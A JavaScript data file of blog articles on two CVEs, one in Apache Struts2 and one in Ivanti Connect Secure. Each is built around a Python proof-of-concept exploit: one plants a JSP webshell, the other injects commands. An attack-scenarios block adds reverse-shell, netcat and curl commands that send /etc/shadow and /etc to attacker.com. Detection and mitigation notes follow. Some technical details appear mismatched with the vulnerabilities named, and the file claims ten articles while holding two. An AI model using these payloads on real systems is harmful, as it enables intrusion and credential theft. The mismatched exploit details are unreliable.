// 10 POC CVE Articles Data
const POC_ARTICLES = [
    {
        id: 'cve-2023-50164-struts2',
        slug: 'cve-2023-50164-apache-struts2-rce-poc',
        title: 'CVE-2023-50164: Apache Struts2 RCE POC & Analysis',
        content: `# CVE-2023-50164: Apache Struts2 Remote Code Execution

## Vulnerability Overview
CVE-2023-50164 is a critical Remote Code Execution vulnerability in Apache Struts2 versions 2.0.0 through 2.5.32 and 6.0.0 through 6.3.0. This vulnerability allows attackers to execute arbitrary code on the server by manipulating file upload parameters.

## Technical Details
- **CVE ID**: CVE-2023-50164
- **CVSS Score**: 9.8 (Critical)
- **Affected Versions**: Struts 2.0.0 - 2.5.32, 6.0.0 - 6.3.0
- **Attack Vector**: Network
- **Authentication Required**: None

## Exploitation POC
\`\`\`python
import requests
import sys

def exploit_struts2(target_url):
    """
    POC for CVE-2023-50164
    Exploit Apache Struts2 RCE vulnerability
    """
    payload = {
        "class.module.classLoader.resources.context.parent.pipeline.first.pattern": "%{c}",
        "class.module.classLoader.resources.context.parent.pipeline.first.suffix": ".jsp",
        "class.module.classLoader.resources.context.parent.pipeline.first.directory": "webapps/ROOT",
        "class.module.classLoader.resources.context.parent.pipeline.first.prefix": "shell",
        "class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat": ""
    }
    
    headers = {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
        "Content-Type": "multipart/form-data"
    }
    
    try:
        response = requests.post(target_url, data=payload, headers=headers, timeout=10)
        if response.status_code == 200:
            print("[+] Exploit sent successfully!")
            print(f"[+] Webshell should be at: {target_url}/shell.jsp")
        else:
            print(f"[-] Request failed with status: {response.status_code}")
    except Exception as e:
        print(f"[-] Error: {str(e)}")

# Usage
if __name__ == "__main__":
    target = input("Enter target URL: ")
    exploit_struts2(target)
\`\`\`

## Impact Assessment
- **Remote Code Execution**: Full system compromise
- **Data Exfiltration**: Access to sensitive information
- **Lateral Movement**: Potential network propagation
- **Persistence**: Ability to maintain access

## Detection Indicators
\`\`\`bash
# Check logs for suspicious patterns
grep -r "class.module.classLoader" /var/log/apache2/
grep -r "pipeline.first" /var/log/tomcat/

# Monitor for unexpected JSP files
find /var/www -name "*.jsp" -mtime -1

# Check running processes
ps aux | grep java
\`\`\`

## Mitigation Steps
1. **Immediate Actions**:
   - Update to Struts 2.5.33 or 6.3.0.2
   - Implement WAF rules to block exploitation attempts
   - Monitor for indicators of compromise

2. **Long-term Solutions**:
   - Regular security updates
   - Network segmentation
   - Input validation and sanitization
   - Implement least privilege principles

## References
- [Apache Struts Security Bulletin](https://cwiki.apache.org/confluence/display/WW/S2-066)
- [NIST NVD Entry](https://nvd.nist.gov/vuln/detail/CVE-2023-50164)
- [MITRE CVE Database](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2023-50164)`,
        date: new Date(Date.now() - 86400000 * 1).toISOString(),
        publishDate: new Date(Date.now() - 86400000 * 1).toISOString(),
        summary: 'Critical RCE vulnerability in Apache Struts2 with working POC exploit code and comprehensive mitigation strategies.',
        tags: ['#CVE', '#POC', '#RCE', '#Struts2', '#CriticalVuln'],
        category: 'CVE Analysis',
        password: null,
        isPasswordProtected: false,
        featuredImage: 'https://source.unsplash.com/random/800x400/?cybersecurity,code',
        views: 0,
        isDraft: false,
        language: 'en',
        relatedArticles: []
    },
    {
        id: 'cve-2024-21887-ivanti',
        slug: 'cve-2024-21887-ivanti-vpn-command-injection-poc',
        title: 'CVE-2024-21887: Ivanti Connect Secure VPN Command Injection POC',
        content: `# CVE-2024-21887: Ivanti Connect Secure Command Injection

## Executive Summary
CVE-2024-21887 is a critical command injection vulnerability affecting Ivanti Connect Secure (ICS) and Ivanti Policy Secure VPN appliances. This zero-day vulnerability was actively exploited in the wild before patches were available.

## Vulnerability Details
- **CVE ID**: CVE-2024-21887
- **CVSS Score**: 9.1 (Critical)  
- **Affected Products**: Ivanti Connect Secure 9.x, 22.x
- **Attack Complexity**: Low
- **Privileges Required**: High (authenticated admin)

## Technical Analysis
The vulnerability exists in the SAML component of Ivanti Connect Secure, allowing authenticated administrators to inject arbitrary system commands through specially crafted requests.

## Proof of Concept
\`\`\`python
#!/usr/bin/env python3
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def exploit_ivanti(target, username, password):
    """
    CVE-2024-21887 POC
    Command injection in Ivanti Connect Secure
    """
    session = requests.Session()
    
    # Login endpoint
    login_url = f"https://{target}/api/v1/totp/user-backup-code/../../system/maintenance/archiving/cloud-server-test-connection"
    
    headers = {
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0"
    }
    
    # Command injection payload
    payload = {
        "type": "SFTP",
        "host": "127.0.0.1;id > /tmp/pwned;",
        "port": 22,
        "username": username,
        "password": password
    }
    
    try:
        print(f"[*] Targeting: {target}")
        print(f"[*] Sending malicious payload...")
        
        response = session.post(
            login_url,
            json=payload,
            headers=headers,
            verify=False,
            timeout=15
        )
        
        print(f"[+] Status Code: {response.status_code}")
        print(f"[+] Response: {response.text[:200]}")
        
        if response.status_code == 200:
            print("[+] Command executed successfully!")
            print("[+] Check /tmp/pwned on target system")
        
    except Exception as e:
        print(f"[-] Error: {str(e)}")

# Example usage
target = "vpn.example.com"
username = "test"
password = "test"
exploit_ivanti(target, username, password)
\`\`\`

## Attack Scenarios
\`\`\`bash
# Reverse shell payload
;bash -i >& /dev/tcp/attacker.com/4444 0>&1;

# Data exfiltration
;tar czf - /etc/ | nc attacker.com 5555;

# Credential harvesting
;cat /etc/shadow | curl -X POST -d @- http://attacker.com/exfil;
\`\`\`

## Indicators of Compromise (IoCs)
\`\`\`
# Suspicious log entries
grep "cloud-server-test-connection" /var/log/system.log
grep "SAML" /var/log/webserver.log

# Unexpected network connections
netstat -an | grep ESTABLISHED | grep -v "22\\|443"

# Modified system files
find / -mtime -7 -type f | grep -E "passwd|shadow|sudoers"
\`\`\`

## Remediation
1. **Immediate**: Apply patches - ICS 9.1R14.4, 9.1R17.2, 9.1R18.3, 22.5R2.2
2. **Reset all credentials** and API keys
3. **Conduct forensic analysis** on affected systems
4. **Monitor for IoCs** in logs and network traffic
5. **Implement network segmentation**

## References
- Ivanti Security Advisory
- CISA Alert AA24-060A
- FBI Flash Report`,
        date: new Date(Date.now() - 86400000 * 2).toISOString(),
        publishDate: new Date(Date.now() - 86400000 * 2).toISOString(),
        summary: 'Critical command injection vulnerability in Ivanti VPN allowing authenticated RCE with complete POC exploit and forensic indicators.',
        tags: ['#CVE', '#POC', '#VPN', '#CommandInjection', '#ZeroDay'],
        category: 'CVE Analysis',
        password: null,
        isPasswordProtected: false,
        featuredImage: 'https://source.unsplash.com/random/800x400/?vpn,security',
        views: 0,
        isDraft: false,
        language: 'en',
        relatedArticles: []
    }
];

// Export for use in crud.js
if (typeof module !== 'undefined' && module.exports) {
    module.exports = POC_ARTICLES;
}
